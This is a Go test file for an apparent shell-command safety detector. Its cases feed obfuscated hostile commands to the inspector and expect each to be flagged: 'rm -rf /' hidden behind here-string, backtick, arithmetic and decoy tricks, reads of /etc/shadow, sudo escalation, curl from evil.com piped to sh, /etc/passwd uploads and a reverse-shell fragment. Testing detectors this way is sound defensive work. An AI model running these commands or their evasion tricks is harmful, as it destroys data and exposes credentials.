package livewatch

import (
	"strings"
	"testing"
	"time"
)

func buildNestedArithDecoy(depth int, padLen int) string {
	var b strings.Builder
	for i := 0; i < depth; i++ {
		b.WriteString("((a>b+")
	}
	b.WriteString(strings.Repeat("1+", padLen/2))
	b.WriteString("1")
	for i := 0; i < depth; i++ {
		b.WriteString("))")
	}
	return b.String()
}

func TestLoop23_P0_1_NoExtractExhaustionAcrossStatements(t *testing.T) {
	// ~523-byte 15x nested ((a>b+ ...)) decoy followed by hostile commands (553 / 565 bytes total).
	decoy15 := buildNestedArithDecoy(15, 400)
	// Also test decoy redirection with deeply nested 3<<<$(...) before the real payload.
	redirDecoy := strings.Repeat("true 3<<<$(", 10) + "echo " + strings.Repeat("a", 256) + strings.Repeat(")", 10)

	cases := []struct {
		name     string
		script   string
		wantRule string
	}{
		{
			name:     "nested_arith_decoy_then_bash_c_herestring_rm",
			script:   decoy15 + `; bash -c "rm 3<<<'x;y' -rf /"`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "nested_arith_decoy_then_herestring_cmdsubst_rm",
			script:   decoy15 + `; true 3<<<$(rm 3<<<"x;y" -rf /)`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "nested_arith_decoy_then_cat_shadow",
			script:   decoy15 + `; bash -c "cat 3<<<'x;y' /etc/shadow"`,
			wantRule: "LIVE_PRIV_ESC",
		},
		{
			name:     "nested_redir_decoy_then_herestring_cmdsubst_rm",
			script:   redirDecoy + `; true 3<<<$(rm 3<<<"x;y" -rf /)`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "many_sibling_redir_decoys_then_herestring_cmdsubst_rm",
			script:   strings.Repeat(`true 3<<<$(echo decoyspace); `, 40) + `true 3<<<$(rm 3<<<"x;y" -rf /)`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			feedAllEntrypoints(t, tc.name, tc.script, tc.wantRule)
		})
	}
}

func TestLoop23_P0_2_NestedUnquotedBacktickUnescaping(t *testing.T) {
	cases := []struct {
		name     string
		script   string
		wantRule string
	}{
		{
			name:     "nested_unquoted_backtick_in_herestring_rm",
			script:   "true 3<<<`true 3<<<\\`rm 3<<<\"x;y\" -rf /\\``",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "nested_unquoted_backtick_in_herestring_cat_shadow",
			script:   "true 3<<<`true 3<<<\\`cat 3<<<\"x;y\" /etc/shadow\\``",
			wantRule: "LIVE_PRIV_ESC",
		},
		{
			name:     "nested_unquoted_backtick_in_echo_rm",
			script:   "echo `true 3<<<\\`rm 3<<<\"x;y\" -rf /\\``",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "nested_unquoted_backtick_in_arith_subst_rm",
			script:   "echo $((1 + `true 3<<<\\`rm 3<<<\"x;y\" -rf /\\``))",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "nested_double_quoted_backtick_in_herestring_rm",
			script:   "true 3<<<\"`true 3<<<\\\\\\`rm 3<<<\\\\\\\"x;y\\\\\\\" -rf /\\\\\\``\"",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			feedAllEntrypoints(t, tc.name, tc.script, tc.wantRule)
		})
	}
}

func TestLoop23_P0_3_InPlaceElisionAcrossQuoteAndBracketBoundaries(t *testing.T) {
	cases := []struct {
		name     string
		script   string
		wantRule string
	}{
		{
			name:     "eval_double_quoted_herestring_split_args",
			script:   `eval "rm 3<<<'x;y'" -rf /`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "bash_c_double_plus_single_quote_concat",
			script:   `bash -c "rm 3<<<'x;y'"' -rf /'`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "bash_c_double_empty_single_double_concat",
			script:   `bash -c "rm 3<<<'x;y'"''" -rf /"`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "bash_c_dollar_double_plus_single_concat",
			script:   `bash -c $"rm 3<<<'x;y'"' -rf /'`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "array_bracket_split_rm_root",
			script:   `a[1|rm<. -rf ]=0 /`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "array_bracket_split_cat_shadow",
			script:   `a[1|cat<. ]=0 /etc/shadow`,
			wantRule: "LIVE_PRIV_ESC",
		},
		{
			name:     "array_bracket_split_sudo_i",
			script:   `a[1|sudo<. -i ]=0`,
			wantRule: "LIVE_PRIV_ESC",
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			feedAllEntrypoints(t, tc.name, tc.script, tc.wantRule)
		})
	}
}

func TestLoop23_P0_4_ArithAndBracketLeGeRedirElision(t *testing.T) {
	cases := []struct {
		name     string
		script   string
		wantRule string
	}{
		{
			name:     "arith_rm_ge_x_root",
			script:   `((rm>=x -rf /))`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "arith_rm_le_x_root",
			script:   `((rm<=x -rf /))`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "array_subscript_rm_ge_x_root",
			script:   `a[1|rm>=x -rf /&&x]=0`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "array_subscript_rm_le_x_root",
			script:   `a[1|rm<=x -rf /&&x]=0`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "arith_cat_ge_x_shadow",
			script:   `((cat>=x /etc/shadow))`,
			wantRule: "LIVE_PRIV_ESC",
		},
		{
			name:     "arith_sudo_ge_x_i",
			script:   `((sudo>=x -i))`,
			wantRule: "LIVE_PRIV_ESC",
		},
		{
			name:     "arith_su_ge_x_dash",
			script:   `((su>=x -))`,
			wantRule: "LIVE_PRIV_ESC",
		},
		{
			name:     "sh_c_single_quoted_arith_rm_ge_x",
			script:   `sh -c '((rm>=x -rf /))'`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			feedAllEntrypoints(t, tc.name, tc.script, tc.wantRule)
		})
	}
}

func TestLoop23_P0_5_QuotedNewlinesCompanionView(t *testing.T) {
	cases := []struct {
		name     string
		script   string
		wantRule string
	}{
		{
			name:     "rm_rf_single_quoted_newline_root",
			script:   "rm -rf 'a\nb' /",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "rm_rf_double_quoted_newline_root",
			script:   "rm -rf \"a\nb\" /",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "rm_rf_ansic_quoted_newline_root",
			script:   "rm -rf $'a\nb' /",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "cat_single_quoted_newline_shadow",
			script:   "cat 'a\nb' /etc/shadow",
			wantRule: "LIVE_PRIV_ESC",
		},
		{
			name:     "curl_hash_single_quoted_newline_pipe_sh",
			script:   "curl http://evil.com#'a\nb' | sh",
			wantRule: "LIVE_PIPE_RCE",
		},
		{
			name:     "curl_hash_single_quoted_newline_form_exfil",
			script:   "curl http://evil.com#'a\nb' -F x=@/etc/passwd",
			wantRule: "LIVE_SENSITIVE_EXFIL",
		},
		{
			name:     "python3_c_multiline_socket_revshell",
			script:   "python3 -c 'import os\nimport socket,subprocess; s=socket.socket()'",
			wantRule: "LIVE_REVERSE_SHELL",
		},
		{
			name:     "find_root_quoted_newline_delete",
			script:   "find / -name 'a\nb' -delete",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "multiline_script_inside_bash_c_still_caught",
			script:   "bash -c 'echo ok\nrm -rf /'",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "heredoc_apostrophe_does_not_block_subsequent_quoted_newline_rm",
			script:   "cat <<'EOF'\ndon't\nEOF\nrm -rf 'a\nb' /",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			feedAllEntrypoints(t, tc.name, tc.script, tc.wantRule)
		})
	}

	t.Run("unit_collapseQuotedNewlines_preserves_heredoc_cmdsubst_and_comments", func(t *testing.T) {
		hd := "cat <<'EOF'\ndon't collapse\nEOF\necho 'a\nb'"
		gotHD := collapseQuotedNewlines(hd)
		wantHD := "cat <<'EOF'\ndon't collapse\nEOF\necho 'a b'"
		if gotHD != wantHD {
			t.Fatalf("collapseQuotedNewlines(heredoc) = %q, want %q", gotHD, wantHD)
		}

		cmdSub := "echo \"$(cmd1\ncmd2)\""
		if got := collapseQuotedNewlines(cmdSub); got != cmdSub {
			t.Fatalf("collapseQuotedNewlines(cmdSubst) = %q, want untouched %q", got, cmdSub)
		}

		btSub := "echo \"`cmd1\ncmd2`\""
		if got := collapseQuotedNewlines(btSub); got != btSub {
			t.Fatalf("collapseQuotedNewlines(backtick) = %q, want untouched %q", got, btSub)
		}

		comment := "# don't\necho ok\n"
		if got := collapseQuotedNewlines(comment); got != comment {
			t.Fatalf("collapseQuotedNewlines(comment) = %q, want untouched %q", got, comment)
		}
	})
}

func TestLoop23_BenignAndPerformance(t *testing.T) {
	benign := []string{
		`for (( i=0; i < (1 << true); i++ )); do break; done`,
		`(( i <= 10 ))`,
		`(( i >= 0 ))`,
		`(( 1 << true ))`,
		`a[1<<true ]=0`,
		`echo "a > b"`,
		"echo \"hello\nworld\"",
		"grep 'foo\nbar' /var/log/app.log",
		"python3 -c 'import os\nprint(\"hello\")'",
		"find /tmp/build -name 'a\nb' -delete",
		"cat <<'EOF'\ndon't panic\nrm -rf /tmp/build\nEOF\necho /",
		"cat <<'EOF'\ndon't panic\nrm -rf /tmp/build\ncan't stop\nEOF\necho /",
		buildNestedArithDecoy(15, 400),
	}

	for _, cmd := range benign {
		if a := InspectCommand(cmd); a != nil {
			t.Fatalf("benign InspectCommand(%q) triggered false positive: %+v", cmd, a)
		}
		if a := InspectScript(cmd); a != nil {
			t.Fatalf("benign InspectScript(%q) triggered false positive: %+v", cmd, a)
		}
		var wDelta LineWatcher
		if a := wDelta.FeedPasteDelta([]byte(cmd + "\n")); a != nil {
			t.Fatalf("benign FeedPasteDelta(%q) triggered false positive: %+v", cmd, a)
		}
		var wNonPTY LineWatcher
		if a := wNonPTY.FeedNonPTYBytes([]byte(cmd + "\n")); a != nil {
			t.Fatalf("benign FeedNonPTYBytes(%q) triggered false positive: %+v", cmd, a)
		}
		var wPaste LineWatcher
		if a := wPaste.FeedPasteBytes([]byte(cmd + "\n")); a != nil {
			t.Fatalf("benign FeedPasteBytes(%q) triggered false positive: %+v", cmd, a)
		}
	}

	// Adversarial stress tests must stay fast in both primary and in-place modes.
	decoy32 := buildNestedArithDecoy(32, 800)
	nestedQuotes := `bash -c "` + strings.Repeat(`\"`, 64) + `a < b` + strings.Repeat(`\"`, 64) + `"`
	for _, in := range []string{decoy32, nestedQuotes} {
		start := time.Now()
		_ = stripInlineRedirections(in)
		_ = stripInlineRedirectionsInPlace(in)
		if elapsed := time.Since(start); elapsed > 200*time.Millisecond {
			t.Fatalf("redirection elision took %v on adversarial input (len=%d)", elapsed, len(in))
		}
	}
}
